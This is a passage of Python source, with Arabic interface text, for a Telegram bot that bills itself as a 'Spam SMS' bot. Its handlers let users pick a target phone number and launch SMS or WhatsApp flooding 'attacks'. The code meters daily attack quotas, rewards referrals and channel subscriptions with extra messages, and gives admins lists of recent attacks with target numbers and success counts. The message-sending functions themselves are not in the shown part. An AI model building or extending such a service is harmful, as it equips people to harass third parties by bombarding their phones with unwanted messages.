    """معالجة إلغاء حظر الرقم"""
    chat_id = message.chat.id
    number = message.text.strip()
    
    if db.unban_number(number):
        safe_send_message(chat_id, f"✅ تم إلغاء حظر الرقم {number} بنجاح!")
    else:
        safe_send_message(chat_id, "❌ الرقم غير محظور أو حدث خطأ!")

@bot.message_handler(commands=['bannedlist'])
def show_banned_list(message):
    """عرض قائمة المحظورين (للأدمن فقط)"""
    chat_id = message.chat.id
    
    if not is_admin(chat_id):
        safe_send_message(chat_id, "❌ هذا الأمر متاح للأدمن فقط!")
        return
    
    banned_users_list = db.get_banned_users()
    banned_numbers_list = db.get_banned_numbers()
    
    banned_text = "🚫 *قائمة المحظورين*\n\n"
    
    if banned_users_list:
        banned_text += "👤 *المستخدمين المحظورين:*\n"
        for user in banned_users_list[:10]:  # عرض أول 10 فقط
            user_id, reason, ban_date, username, banned_by = user
            banned_text += f"├ ID: `{user_id}`\n"
            banned_text += f"├ اليوزر: @{username or 'لا يوجد'}\n"
            banned_text += f"├ السبب: {reason or 'غير محدد'}\n"
            banned_text += f"└ التاريخ: {ban_date[:10]}\n\n"
        
        if len(banned_users_list) > 10:
            banned_text += f"📋 ... و {len(banned_users_list) - 10} أكثر\n\n"
    else:
        banned_text += "👤 *لا يوجد مستخدمين محظورين*\n\n"
    
    if banned_numbers_list:
        banned_text += "📱 *الأرقام المحظورة:*\n"
        for number in banned_numbers_list[:10]:  # عرض أول 10 فقط
            num, reason, ban_date, banned_by = number
            banned_text += f"├ الرقم: `{num}`\n"
            banned_text += f"├ السبب: {reason or 'غير محدد'}\n"
            banned_text += f"└ التاريخ: {ban_date[:10]}\n\n"
        
        if len(banned_numbers_list) > 10:
            banned_text += f"📋 ... و {len(banned_numbers_list) - 10} أكثر\n"
    else:
        banned_text += "📱 *لا يوجد أرقام محظورة*"
    
    safe_send_message(chat_id, banned_text, parse_mode='Markdown')

@bot.message_handler(commands=['recent_attacks'])
def show_recent_attacks(message):
    """عرض آخر الهجمات (للأدمن فقط)"""
    chat_id = message.chat.id
    
    if not is_admin(chat_id):
        safe_send_message(chat_id, "❌ هذا الأمر متاح للأدمن فقط!")
        return
    
    recent_attacks = db.get_recent_attacks(10)
    
    if not recent_attacks:
        safe_send_message(chat_id, "📊 لا توجد هجمات مسجلة بعد.")
        return
    
    attacks_text = "📊 *آخر 10 هجمات*\n\n"
    
    for attack in recent_attacks:
        attack_type = attack[0]
        user_id = attack[1]
        target_number = attack[2]
        count = attack[3]
        success = attack[4]
        failure = attack[5]
        start_time = attack[6]
        username = attack[9] or "مستخدم"
        
        attacks_text += f"🎯 *{attack_type}*\n"
        attacks_text += f"├ المستخدم: @{username} (`{user_id}`)\n"
        attacks_text += f"├ الرقم: `{target_number}`\n"
        attacks_text += f"├ العدد: {count}\n"
        attacks_text += f"├ الناجح: {success}\n"
        attacks_text += f"├ الفاشل: {failure}\n"
        attacks_text += f"└ الوقت: {start_time[11:16]}\n\n"
    
    safe_send_message(chat_id, attacks_text, parse_mode='Markdown')

@bot.message_handler(commands=['backup'])
def backup_database(message):
    """نسخ قاعدة البيانات (للأدمن فقط)"""
    chat_id = message.chat.id
    
    if not is_admin(chat_id):
        safe_send_message(chat_id, "❌ هذا الأمر متاح للأدمن فقط!")
        return
    
    safe_send_message(chat_id, "🔄 جاري إنشاء نسخة احتياطية...")
    
    backup_path = db.backup_database()
    
    if backup_path:
        safe_send_message(chat_id, f"✅ تم إنشاء نسخة احتياطية في: `{backup_path}`")
    else:
        safe_send_message(chat_id, "❌ فشل في إنشاء النسخة الاحتياطية!")

@bot.message_handler(commands=['deletemission'])
def delete_mission_command(message):
    """حذف مهمة (للأدمن فقط)"""
    chat_id = message.chat.id
    
    if not is_admin(chat_id):
        safe_send_message(chat_id, "❌ هذا الأمر متاح للأدمن فقط!")
        return
    
    missions = db.get_active_missions()
    
    if not missions:
        safe_send_message(chat_id, "❌ لا توجد مهام نشطة لحذفها!")
        return
    
    missions_text = "🎯 *اختر المهمة التي تريد حذفها:*\n\n"
    
    for mission in missions:
        mission_id = mission[0]
        mission_type = mission[1]
        mission_target = mission[2]
        missions_text += f"#{mission_id} - {mission_type}: {mission_target}\n"
    
    missions_text += "\n🔢 أرسل رقم المهمة التي تريد حذفها:"
    
    msg = bot.send_message(chat_id, missions_text, parse_mode='Markdown')
    bot.register_next_step_handler(msg, process_delete_mission)

def process_delete_mission(message):
    """معالجة حذف المهمة"""
    chat_id = message.chat.id
    mission_id = message.text.strip()
    
    if not mission_id.isdigit():
        safe_send_message(chat_id, "❌ رقم المهمة يجب أن يكون رقماً!")
        return
    
    mission_id = int(mission_id)
    
    # التحقق من وجود المهمة
    mission = db.get_mission(mission_id)
    if not mission:
        safe_send_message(chat_id, "❌ المهمة غير موجودة!")
        return
    
    if db.delete_mission(mission_id):
        safe_send_message(chat_id, f"✅ تم حذف المهمة #{mission_id} بنجاح!")
    else:
        safe_send_message(chat_id, "❌ فشل في حذف المهمة!")

# ========== تعديل دالة البدء ==========
@bot.message_handler(commands=['start'])
def send_welcome(message):
    """معالج أمر البدء"""
    chat_id = message.chat.id
    
    # التحقق إذا كان المستخدم محظور
    if db.is_user_banned(chat_id):
        safe_send_message(chat_id, "🚫 أنت محظور من استخدام البوت!\n\nللاستفسار، راسل الأدمن: @MsForextrading9")
        return
    
    # التحقق من وجود معامل الدعوة
    referral_code = None
    referred_by = None
    referrer_info = None
    
    if len(message.text.split()) > 1:
        referral_code = message.text.split()[1]
        
        # البحث عن صاحب كود الدعوة
        cursor = db.conn.cursor()
        cursor.execute('SELECT user_id, username FROM users WHERE referral_code = ?', (referral_code,))
        result = cursor.fetchone()
        if result:
            referred_by = result[0]
            referrer_info = result[1] or "مستخدم"

    # التحقق من الاشتراك
    if not check_subscription(chat_id):
        markup = types.InlineKeyboardMarkup()
        channel_button = types.InlineKeyboardButton("📢 قناة البوت", url=f"https://t.me/{CHANNEL_USERNAME[1:]}")
        check_button = types.InlineKeyboardButton("✅ تحقق من الاشتراك", callback_data="check_subscription")
        markup.add(channel_button, check_button)
        
        bot.send_message(
            chat_id,
            f"⚠️ **يجب الاشتراك في القناة أولاً**\n\n"
            f"📢 {CHANNEL_USERNAME}\n\n"
            "اشترك ثم اضغط على زر التحقق",
            reply_markup=markup
        )
        return
    
    # التحقق إذا كان رابط MSC
    is_msc_link = False
    msc_gift = 0
    msc_owner = None
    msc_owner_info = None
    
    if referral_code and referral_code.startswith('msc_'):
        # التحقق إذا كان المستخدم استخدم هذا الرابط من قبل
        if db.has_used_msc_link(chat_id, referral_code):
            bot.send_message(chat_id, "❌ لقد استخدمت رابط MSC هذا من قبل! يمكنك استخدام كل رابط مرة واحدة فقط.")
            # متابعة بدون منح هدية
        else:
            cursor = db.conn.cursor()
            cursor.execute('SELECT owner_id, gift_count, current_users, max_users FROM msc_links WHERE referral_code = ?', (referral_code,))
            msc_result = cursor.fetchone()
            
            if msc_result:
                msc_owner, msc_gift, current_users, max_users = msc_result
                
                # الحصول على معلومات صاحب رابط MSC
                cursor.execute('SELECT username FROM users WHERE user_id = ?', (msc_owner,))
                owner_result = cursor.fetchone()
                msc_owner_info = owner_result[0] if owner_result else "مستخدم"
                
                # التحقق إذا لم يتعد الحد الأقصى
                if current_users < max_users:
                    is_msc_link = True
                    
                    # تحديث عدد المستخدمين الحاليين
                    cursor.execute('UPDATE msc_links SET current_users = current_users + 1 WHERE referral_code = ?', (referral_code,))
                    db.conn.commit()
                    
                    # تسجيل استخدام الرابط
                    db.mark_msc_link_used(chat_id, referral_code)
                    
                    # منح الهدية للمستخدم الجديد
                    db.update_usage(chat_id, sms_count=-msc_gift)
                    
                    # إرسال إشعار مفصل لصاحب الرابط
                    try:
                        new_user_name = message.from_user.first_name or "مستخدم جديد"
                        new_user_id = message.from_user.id
                        new_username = f"@{message.from_user.username}" if message.from_user.username else "لا يوجد"
                        
                        msc_notification = f"""
🎉 *انضم شخص جديد من خلال رابط MSC الخاص بك!*

👤 *معلومات المنضم:*
├ الاسم: {new_user_name}
├ اليوزر: {new_username}
├ الايدي: `{new_user_id}`
└ الرابط: [اضغط للدردشة](tg://user?id={new_user_id})

🎁 *التفاصيل:*
├ الهدية الممنوحة: {msc_gift} رسالة
├ العدد الحالي: {current_users + 1}/{max_users}
├ رابطك: `{referral_code}`
└ التاريخ: {datetime.now().strftime('%Y-%m-%d %H:%M:%S')}

💎 *إحصائياتك:*
• إجمالي المنضمين: {current_users + 1}
• باقي من {max_users - (current_users + 1)} مقعد
"""
                        bot.send_message(
                            msc_owner,
                            msc_notification,
                            parse_mode='Markdown',
                            disable_web_page_preview=True
                        )
                        print(f"{GREEN}✅ تم إرسال إشعار MSC مفصل إلى {msc_owner}{RESET_COLOR}")
                    except Exception as e:
                        print(f"{RED}❌ خطأ في إرسال إشعار MSC: {e}{RESET_COLOR}")

    # إضافة المستخدم إلى قاعدة البيانات (إذا كان مستخدم جديد)
    user_exists = db.get_user(chat_id)
    if not user_exists:
        referral_code_regular = generate_referral_code(chat_id)
        db.add_user(chat_id, message.from_user.username or "مستخدم", referral_code_regular, referred_by)
        
        # إرسال إشعار مفصل للمدعو إذا كان هناك دعوة عادية (وليس MSC)
        if referred_by and not is_msc_link:
            try:
                new_user_name = message.from_user.first_name or "مستخدم جديد"
                new_user_id = message.from_user.id
                new_username = f"@{message.from_user.username}" if message.from_user.username else "لا يوجد"
                
                referral_notification = f"""🎉 *تم انضمام جديد من خلال رابطك!*

👤 *معلومات المنضم:*
├ الاسم: {new_user_name}
├ اليوزر: {new_username} 
├ الايدي: `{new_user_id}`
└ الرابط: [اضغط للدردشة](tg://user?id={new_user_id})

🎁 *المكافأة:*
├ +{USER_LEVELS[db.get_user_level(referred_by)]['referral_bonus']} رسالة إضافية لك
├ كود دعوتك: `{referral_code}`
└ التاريخ: {datetime.now().strftime('%Y-%m-%d %H:%M:%S')}

📊 *إحصائيات دعواتك:*
• إجمالي المدعوين: {db.get_referral_info(referred_by)['total_referrals']}
• باقي {USER_LEVELS[db.get_user_level(referred_by)]['daily_sms_limit'] - db.get_remaining_limits(referred_by)['sms_used']} رسالة اليوم
"""
                bot.send_message(
                    referred_by,
                    referral_notification,
                    parse_mode='Markdown',
                    disable_web_page_preview=True
                )
                print(f"{GREEN}✅ تم إرسال إشعار دعوة مفصل إلى {referred_by}{RESET_COLOR}")
            except Exception as e:
                print(f"{RED}❌ خطأ في إرسال إشعار الدعوة: {e}{RESET_COLOR}")

    # الحصول على معلومات الباقي اليومي
    limits = db.get_remaining_limits(chat_id)
    referral_info = db.get_referral_info(chat_id)
    
    # التحقق من وجود كود دعوة وإنشاء واحد إذا لم يكن موجود
    if not referral_info['referral_code']:
        new_referral_code = generate_referral_code(chat_id)
        
        # تحديث كود الدعوة في قاعدة البيانات
        cursor = db.conn.cursor()
        cursor.execute('UPDATE users SET referral_code = ? WHERE user_id = ?', (new_referral_code, chat_id))
        db.conn.commit()
        
        # تحديث referral_info
        referral_info['referral_code'] = new_referral_code
    
    welcome_text = f"""
🚀 أهلاً بك في بوت Spam SMS الذكي! 🚀

🎯 *مستواك: {limits['user_level'].upper()}*

📊 *حدودك اليومية:*
├ 📨 SMS متبقي: {limits['sms_remaining']}/{limits['daily_sms_limit']}
├ 💬 واتساب متبقي: {limits['whatsapp_remaining']}/{limits['daily_whatsapp_limit']}
├ 🔢 حد لكل رقم: {limits['per_number_hourly_limit']}/ساعة
└ 🔄 يتم التجديد تلقائياً كل 24 ساعة
"""

    # إضافة رسالة الهدية إذا كان من رابط MSC
    if is_msc_link:
        welcome_text += f"""
🎁 *تهانينا! حصلت على هدية من {msc_owner_info}:*
├ +{msc_gift} رسالة إضافية
├ رابط MSC: `{referral_code}`
└ تمت إضافتها تلقائياً لرصيدك
"""

    # إضافة رسالة ترحيب خاصة إذا كان من دعوة عادية
    elif referred_by:
        welcome_text += f"""
🤝 *مرحباً بك من خلال دعوة {referrer_info}!*
├ +{USER_LEVELS[db.get_user_level(referred_by)]['referral_bonus']} رسالة ترحيب
├ تمت مكافأة الداعي أيضاً
└ استمتع باستخدام البوت
"""

    welcome_text += f"""
🎯 *نظام الدعوات:*
├ 👥 عدد دعواتك: {referral_info['total_referrals']}
├ 🎁 مكافأة الدعوة: +{USER_LEVELS[limits['user_level']]['referral_bonus']} رسالة
└ 🔗 كود دعوتك: `{referral_info['referral_code']}`

⚡️ * قم بالاختيار من الزراير في الاسفل :*

"""

    # إضافة MSC للأدمن فقط
    if is_admin(chat_id):
        welcome_text += "/msc - إنشاء رابط هدايا MSC (أدمن)\n"
        welcome_text += "/addmission - إضافة مهمة جديدة (أدمن)\n"

    welcome_text += f"\n🆔 *ايديك:* `{chat_id}`\n"
    welcome_text += "\nBot by : t.me/m/iA3UAKzdNzhk"

    markup = types.ReplyKeyboardMarkup(resize_keyboard=True, row_width=2)
    btn_attack = types.KeyboardButton('🚀 بدء الهجوم SMS')
    btn_whatsapp = types.KeyboardButton('💬 سبام واتساب')
    btn_status = types.KeyboardButton('📊 حالة النظام')
    btn_invites = types.KeyboardButton('👥 دعواتي')
    btn_missions = types.KeyboardButton('🎯 المهام')
    btn_cancel = types.KeyboardButton('❌ إلغاء العملية')
    
    buttons = [btn_attack, btn_whatsapp, btn_status, btn_invites, btn_missions, btn_cancel]
    
    if is_admin(chat_id):
        btn_msc = types.KeyboardButton('🎁 رابط MSC')
        btn_admin = types.KeyboardButton('👑 لوحة الأدمن')
        buttons.extend([btn_msc, btn_admin])
    
    markup.add(*buttons)
    
    bot.send_message(chat_id, welcome_text, reply_markup=markup, parse_mode='Markdown')

# ========== معالجات الأزرار ==========
@bot.message_handler(func=lambda message: message.text == '🚀 بدء الهجوم SMS')
def handle_attack_button(message):
    start_attack(message)

@bot.message_handler(func=lambda message: message.text == '💬 سبام واتساب')
def handle_whatsapp_button(message):
    start_whatsapp_attack(message)

@bot.message_handler(func=lambda message: message.text == '📊 حالة النظام')
def handle_status_button(message):
    system_status(message)

@bot.message_handler(func=lambda message: message.text == '👥 دعواتي')
def handle_invites_button(message):
    show_referral_info(message)

@bot.message_handler(func=lambda message: message.text == '🎯 المهام')
def handle_missions_button(message):
    show_missions(message)

@bot.message_handler(func=lambda message: message.text == '❌ إلغاء العملية')
def handle_cancel_button(message):
    cancel_operation(message)

@bot.message_handler(func=lambda message: message.text == '🎁 رابط MSC')
def handle_msc_button(message):
    if is_admin(message.chat.id):
        start_msc_system(message)
    else:
        bot.send_message(message.chat.id, "❌ هذا الأمر متاح للأدمن فقط!")

@bot.message_handler(func=lambda message: message.text == '👑 لوحة الأدمن')
def handle_admin_button(message):
    if is_admin(message.chat.id):
        show_admin_panel(message)
    else:
        bot.send_message(message.chat.id, "❌ هذا الأمر متاح للأدمن فقط!")

# ========== نظام الإلغاء ==========
def cancel_operation(message):
    """إلغاء العملية الحالية"""
    chat_id = message.chat.id
    
    # حذف الجلسة النشطة إذا كانت موجودة
    active_session = db.get_active_session(chat_id)
    if active_session:
        db.delete_active_session(chat_id)
        bot.send_message(chat_id, "✅ تم إلغاء العملية الحالية بنجاح.")
    else:
        bot.send_message(chat_id, "ℹ️ لا توجد عملية نشطة لإلغائها.")

# ========== نظام المهام ==========
@bot.message_handler(commands=['missions'])
def show_missions(message):
    """عرض المهام المتاحة"""
    chat_id = message.chat.id
    
    missions = db.get_active_missions()
    completed_missions = db.get_user_completed_missions(chat_id)
    
    if not missions:
        safe_send_message(chat_id, "🎯 *المهام المتاحة*\n\n❌ لا توجد مهام متاحة حالياً.")
        return
    
    missions_text = "🎯 *المهام المتاحة*\n\n"
    
    for mission in missions:
        try:
            mission_id = mission[0]
            mission_type = mission[1]
            mission_target = mission[2]
            reward_sms = mission[3]
            reward_whatsapp = mission[4]
            creator_username = mission[8] if len(mission) > 8 else "Admin"
            
            # التحقق إذا كانت المهمة مكتملة
            completed = any(cm[0] == mission_id for cm in completed_missions)
            status = "✅ مكتملة" if completed else "🟡 متاحة"
            
            missions_text += f"📋 *المهمة #{mission_id}*\n"
            missions_text += f"• النوع: {mission_type}\n"
            missions_text += f"• الهدف: {mission_target}\n"
            missions_text += f"• المكافأة: {reward_sms} SMS, {reward_whatsapp} واتساب\n"
            missions_text += f"• المنشئ: {creator_username}\n"
            missions_text += f"• الحالة: {status}\n"
            
            if not completed:
                missions_text += f"• استخدم /claim_{mission_id} للمطالبة\n"
            
            missions_text += "────────────────────\n\n"
            
        except Exception as e:
            print(f"{RED}❌ خطأ في معالجة المهمة: {e}{RESET_COLOR}")
            continue
    
    safe_send_message(chat_id, missions_text, parse_mode='Markdown')

@bot.message_handler(commands=['addmission'])
def add_mission_command(message):
    """إضافة مهمة جديدة (للأدمن فقط)"""
    chat_id = message.chat.id
    
    if not is_admin(chat_id):
        bot.send_message(chat_id, "❌ هذا الأمر متاح للأدمن فقط!")
        return
    
    msg = bot.send_message(chat_id, "🎯 اختر نوع المهمة:\n\n1. اشتراك قناة\n2. تفعيل بوت\n3. مهمة نصية")
    bot.register_next_step_handler(msg, process_mission_type)

def process_mission_type(message):
    chat_id = message.chat.id
    mission_type_choice = message.text.strip()
    
    mission_types = {
        '1': 'اشتراك قناة',
        '2': 'تفعيل بوت', 
        '3': 'مهمة نصية'
    }
    
    if mission_type_choice not in mission_types:
        bot.send_message(chat_id, "❌ اختيار غير صحيح! الرجاء الاختيار من 1-3")
        return
    
    mission_type = mission_types[mission_type_choice]
    user_sessions[chat_id] = {'mission_type': mission_type}
    
    if mission_type == 'اشتراك قناة':
        msg = bot.send_message(chat_id, "📢 أدخل معرف القناة (مثال: @channel_username):")
    elif mission_type == 'تفعيل بوت':
        msg = bot.send_message(chat_id, "🤖 أدخل معرف البوت (مثال: @bot_username):")
    else:
        msg = bot.send_message(chat_id, "📝 أدخل وصف المهمة النصية:")
    
    bot.register_next_step_handler(msg, process_mission_target)

def process_mission_target(message):
    chat_id = message.chat.id
    mission_target = message.text.strip()
    
    if not mission_target:
        bot.send_message(chat_id, "❌ يجب إدخال هدف المهمة!")
        return
    
    user_sessions[chat_id]['mission_target'] = mission_target
    
    msg = bot.send_message(chat_id, "🎁 كم رسالة SMS تريد منحها كمكافأة؟")
    bot.register_next_step_handler(msg, process_mission_reward_sms)

def process_mission_reward_sms(message):
    chat_id = message.chat.id
    reward_sms = message.text.strip()
    
    if not reward_sms.isdigit() or int(reward_sms) < 0:
        bot.send_message(chat_id, "❌ عدد غير صحيح! الرجاء إدخال رقم صالح.")
        return
    
    user_sessions[chat_id]['reward_sms'] = int(reward_sms)
    
    msg = bot.send_message(chat_id, "🎁 كم رسالة واتساب تريد منحها كمكافأة؟")
    bot.register_next_step_handler(msg, process_mission_reward_whatsapp)

def process_mission_reward_whatsapp(message):
    chat_id = message.chat.id
    reward_whatsapp = message.text.strip()
    
    if not reward_whatsapp.isdigit() or int(reward_whatsapp) < 0:
        bot.send_message(chat_id, "❌ عدد غير صحيح! الرجاء إدخال رقم صالح.")
        return
    
    mission_data = user_sessions.get(chat_id, {})
    
    # إضافة المهمة إلى قاعدة البيانات
    mission_id = db.add_mission(
        mission_data['mission_type'],
        mission_data['mission_target'],
        mission_data['reward_sms'],
        int(reward_whatsapp),
        chat_id
    )
    
    mission_text = f"""
✅ *تم إنشاء المهمة بنجاح!*

📋 *تفاصيل المهمة:*
├ 🆔 رقم المهمة: #{mission_id}
├ 🎯 النوع: {mission_data['mission_type']}
├ 🎯 الهدف: {mission_data['mission_target']}
├ 🎁 المكافأة: {mission_data['reward_sms']} SMS, {reward_whatsapp} واتساب
├ 👤 المنشئ: أنت
└ 📅 التاريخ: {datetime.now().strftime('%Y-%m-%d %H:%M:%S')}

🔗 *رابط المهمة:*
`https://t.me/{bot.get_me().username}?start=mission_{mission_id}`
"""
    
    bot.send_message(chat_id, mission_text, parse_mode='Markdown')
    
    # مسح بيانات الجلسة
    if chat_id in user_sessions:
        del user_sessions[chat_id]

# معالج للمطالبة بالمهام
@bot.message_handler(func=lambda message: message.text.startswith('/claim_'))
def claim_mission(message):
    """المطالبة بمهمة"""
    chat_id = message.chat.id
    
    try:
        mission_id = int(message.text.replace('/claim_', ''))
        
        # التحقق من وجود المهمة
        missions = db.get_active_missions()
        mission_exists = any(mission[0] == mission_id for mission in missions)
        
        if not mission_exists:
            bot.send_message(chat_id, "❌ المهمة غير موجودة!")
            return
        
        # الحصول على تفاصيل المهمة
        mission = next((m for m in missions if m[0] == mission_id), None)
        if not mission:
            bot.send_message(chat_id, "❌ المهمة غير موجودة!")
            return
        
        mission_id, mission_type, mission_target, reward_sms, reward_whatsapp, created_by, created_date, is_active, creator_username = mission
        
        # التحقق من إكمال المهمة
        if mission_type == 'اشتراك قناة':
            # التحقق من اشتراك المستخدم في القناة
            if not check_subscription_channel(chat_id, mission_target):
                bot.send_message(chat_id, f"❌ لم تشترك في القناة بعد!\n\n📢 {mission_target}\n\nاشترك ثم حاول مرة أخرى.")
                return
        
        elif mission_type == 'تفعيل بوت':
            # يمكن إضافة تحقق من تفعيل البوت هنا
            bot.send_message(chat_id, f"✅ تم تفعيل البوت: {mission_target}\n\nسيتم التحقق من التفعيل...")
            # في الواقع، تحتاج إلى طريقة للتحقق من تفعيل البوت
        
        # إكمال المهمة
        if db.complete_mission(chat_id, mission_id):
            # المطالبة بالمكافأة
            if db.claim_mission_reward(chat_id, mission_id):
                bot.send_message(chat_id, f"""
🎉 *تمت المطالبة بالمهمة بنجاح!*

✅ *المهمة:* {mission_type} - {mission_target}
🎁 *المكافأة الممنوحة:*
├ 📨 +{reward_sms} رسالة SMS
├ 💬 +{reward_whatsapp} رسالة واتساب
└ 📊 تمت إضافتها إلى رصيدك

🔍 *رصيدك الحالي:*
{db.get_remaining_limits(chat_id)['sms_remaining']} SMS, {db.get_remaining_limits(chat_id)['whatsapp_remaining']} واتساب
""")
            else:
                bot.send_message(chat_id, "❌ لم تتمكن من المطالبة بالمكافأة! ربما تكون قد طالبت بها مسبقاً.")
        else:
            bot.send_message(chat_id, "❌ لم تتمكن من إكمال المهمة! ربما تكون قد أكملتها مسبقاً.")
            
    except ValueError:
        bot.send_message(chat_id, "❌ رقم المهمة غير صحيح!")
    except Exception as e:
        bot.send_message(chat_id, f"❌ حدث خطأ: {e}")

def check_subscription_channel(chat_id, channel_username):
    """التحقق من اشتراك المستخدم في قناة محددة"""
    try:
        member = bot.get_chat_member(channel_username, chat_id)
        return member.status in ['member', 'administrator', 'creator']
    except:
        return False

# ========== لوحة الأدمن ==========
def show_admin_panel(message):
    """عرض لوحة تحكم الأدمن"""
    chat_id = message.chat.id
    
    if not is_admin(chat_id):
        return
    
    # إحصائيات النظام
    cursor = db.conn.cursor()
    cursor.execute('SELECT COUNT(*) FROM users')
    total_users = cursor.fetchone()[0]
    
    cursor.execute('SELECT COUNT(*) FROM users WHERE date(last_reset_date) = date("now")')
    active_today = cursor.fetchone()[0]
    
    cursor.execute('SELECT SUM(daily_sms_used), SUM(daily_whatsapp_used) FROM users')
    usage = cursor.fetchone()
    total_sms_today = usage[0] or 0
    total_whatsapp_today = usage[1] or 0
    
    admin_text = f"""
👑 *لوحة تحكم الأدمن*

📊 *إحصائيات النظام:*
├ 👥 إجمالي المستخدمين: {total_users}
├ 🔥 نشط اليوم: {active_today}
├ 📨 SMS مرسل اليوم: {total_sms_today}
├ 💬 واتساب مرسل اليوم: {total_whatsapp_today}
└ ⚡️ هجمات نشطة: {len([s for s in db.conn.execute('SELECT * FROM active_sessions')])}

🛠 *أدوات الأدمن:*
/addmission - إضافة مهمة جديدة
/msc - إنشاء رابط MSC
/broadcast - بث رسالة للمستخدمين
/stats - إحصائيات مفصلة

📈 *المهام النشطة:* {len(db.get_active_missions())}
🔗 *روابط MSC:* {len(db.conn.execute('SELECT * FROM msc_links WHERE is_active = 1').fetchall())}
"""
    
    bot.send_message(chat_id, admin_text, parse_mode='Markdown')

# ========== الأوامر الأساسية ==========
@bot.message_handler(commands=['attack'])
def start_attack(message):
    """بدء هجوم SMS جديد"""
    chat_id = message.chat.id
    
    if not check_subscription(chat_id):
        send_welcome(message)
        return
    
    # التحقق من وجود جلسة نشطة
    active_session = db.get_active_session(chat_id)
    if active_session:
        bot.send_message(chat_id, "⚠️ لديك هجوم نشط بالفعل! استخدم /stop أو ❌ إلغاء العملية لإيقافه أولاً.")
        return
    
    # التحقق من الحدود اليومية
    limits = db.get_remaining_limits(chat_id)
    if limits['sms_remaining'] <= 0:
        bot.send_message(chat_id, f"❌ لقد استنفذت الحد اليومي لـ SMS!\n📨 متبقي: 0/{limits['daily_sms_limit']}\n⏳ يتم التجديد: {get_next_reset_time()}")
        return
    
    # حفظ الجلسة مع زر الإلغاء
    session_data = {'active': True, 'type': 'sms_setup'}
    db.save_active_session(chat_id, session_data)
    
    msg = bot.send_message(chat_id, f"📱 الرجاء إدخال الرقم المستهدف (بدون +):\n\n📨 لديك {limits['sms_remaining']} رسالة متبقية اليوم\n\nاستخدم ❌ إلغاء العملية للإلغاء")
    bot.register_next_step_handler(msg, process_number_sms)

@bot.message_handler(commands=['whatsapp'])
def start_whatsapp_attack(message):
    """بدء هجوم واتساب"""
    chat_id = message.chat.id
    
    if not check_subscription(chat_id):
        send_welcome(message)
        return
    
    # التحقق من وجود جلسة نشطة
    active_session = db.get_active_session(chat_id)
    if active_session:
        bot.send_message(chat_id, "⚠️ لديك هجوم نشط بالفعل! استخدم /stop أو ❌ إلغاء العملية لإيقافه أولاً.")
        return
    
    # التحقق من الحدود اليومية
    limits = db.get_remaining_limits(chat_id)
    if limits['whatsapp_remaining'] <= 0:
        bot.send_message(chat_id, f"❌ لقد استنفذت الحد اليومي لـ واتساب!\n💬 متبقي: 0/{limits['daily_whatsapp_limit']}\n⏳ يتم التجديد: {get_next_reset_time()}")
        return
    
    # حفظ الجلسة مع زر الإلغاء
    session_data = {'active': True, 'type': 'whatsapp_setup'}
    db.save_active_session(chat_id, session_data)
    
    msg = bot.send_message(chat_id, f"📱 الرجاء إدخال الرقم المستهدف لواتساب:\n\n💬 لديك {limits['whatsapp_remaining']} رسالة متبقية اليوم\n\nاستخدم ❌ إلغاء العملية للإلغاء")
    bot.register_next_step_handler(msg, process_number_whatsapp)

@bot.message_handler(commands=['status'])
def system_status(message):
    """عرض حالة النظام"""
    chat_id = message.chat.id
    
    limits = db.get_remaining_limits(chat_id)
    user_info = db.get_user(chat_id)
    referral_info = db.get_referral_info(chat_id)
    
    status_text = f"""
📊 *حالة النظام*

👤 *معلوماتك:*
├ 🆔 ايديك: `{chat_id}`
├ 🔗 كود دعوتك: `{referral_info['referral_code']}`
├ 👥 عدد دعواتك: {referral_info['total_referrals']}
├ 📨 إجمالي مرسلاتك: {user_info[9] if user_info else 0} SMS, {user_info[10] if user_info else 0} واتساب

📈 *حدودك الحالية:*
├ 📨 SMS: {limits['sms_remaining']}/{limits['daily_sms_limit']}
├ 💬 واتساب: {limits['whatsapp_remaining']}/{limits['daily_whatsapp_limit']}
└ 🔄 تجديد بعد: {get_next_reset_time()}

⚡️ *معلومات التشغيل:*
├ 🤖 السيرفر النشط: {current_master}
├ ⚡️ الهجمات النشطة: {len([s for s in db.conn.execute('SELECT * FROM active_sessions')])}
└ 🟢 حالة البوت: {BOT_STATUS}

Bot by : t.me/m/iA3UAKzdNzhk
"""
    
    bot.send_message(chat_id, status_text, parse_mode='Markdown')

@bot.message_handler(commands=['invites'])
def show_referral_info(message):
    """عرض معلومات الدعوات"""
    chat_id = message.chat.id
    user_info = db.get_user(chat_id)
    
    if not user_info:
        bot.send_message(chat_id, "❌ لم يتم العثور على بياناتك!")
        return
    
    referral_info = db.get_referral_info(chat_id)
    limits = db.get_remaining_limits(chat_id)
    
    # إذا لم يكن هناك كود دعوة، ننشئ واحد جديد
    if not referral_info['referral_code']:
        new_referral_code = generate_referral_code(chat_id)
        
        # تحديث كود الدعوة في قاعدة البيانات
        cursor = db.conn.cursor()
        cursor.execute('UPDATE users SET referral_code = ? WHERE user_id = ?', (new_referral_code, chat_id))
        db.conn.commit()
        
        # تحديث referral_info
        referral_info['referral_code'] = new_referral_code
    
    invites_text = f"""
📊 *إحصائيات الدعوات الخاصة بك*

👤 *معلوماتك:*
├ 🆔 ايديك: `{chat_id}`
├ 🔗 كود دعوتك: `{referral_info['referral_code']}`
├ 👥 عدد دعواتك: {referral_info['total_referrals']}
├ 🎁 مكافأة كل دعوة: +{USER_LEVELS[limits['user_level']]['referral_bonus']} رسالة
└ 📨 إجمالي مرسلاتك: {user_info[9]} SMS, {user_info[10]} واتساب

📈 *حدودك الحالية:*
├ 📨 SMS: {limits['sms_remaining']}/{limits['daily_sms_limit']}
├ 💬 واتساب: {limits['whatsapp_remaining']}/{limits['daily_whatsapp_limit']}
└ 🔄 تجديد بعد: {get_next_reset_time()}

🔗 *رابط الدعوة الخاص بك:*
`https://t.me/{bot.get_me().username}?start={referral_info['referral_code']}`

💡 *مشاركة الرابط:*
شارك هذا الرابط مع أصدقائك، لكل صديق ينضم:
• تحصل أنت على +{USER_LEVELS[limits['user_level']]['referral_bonus']} رسالة
• يحصل هو على +{USER_LEVELS[limits['user_level']]['referral_bonus']} رسالة ترحيب
"""

    # إضافة قائمة المدعوين مع معلومات مفصلة
    if referral_info['referrals_list']:
        invites_text += "\n📋 *قائمة المدعوين:*\n"
        for i, (username, join_date) in enumerate(referral_info['referrals_list'][:15], 1):
            # الحصول على معلومات إضافية عن المدعو
            cursor = db.conn.cursor()
            cursor.execute('SELECT user_id FROM users WHERE username = ?', (username,))
            user_result = cursor.fetchone()
            user_id = user_result[0] if user_result else "N/A"
            
            invites_text += f"{i}. @{username} | ID: `{user_id}` | {join_date}\n"
        
        if len(referral_info['referrals_list']) > 15:
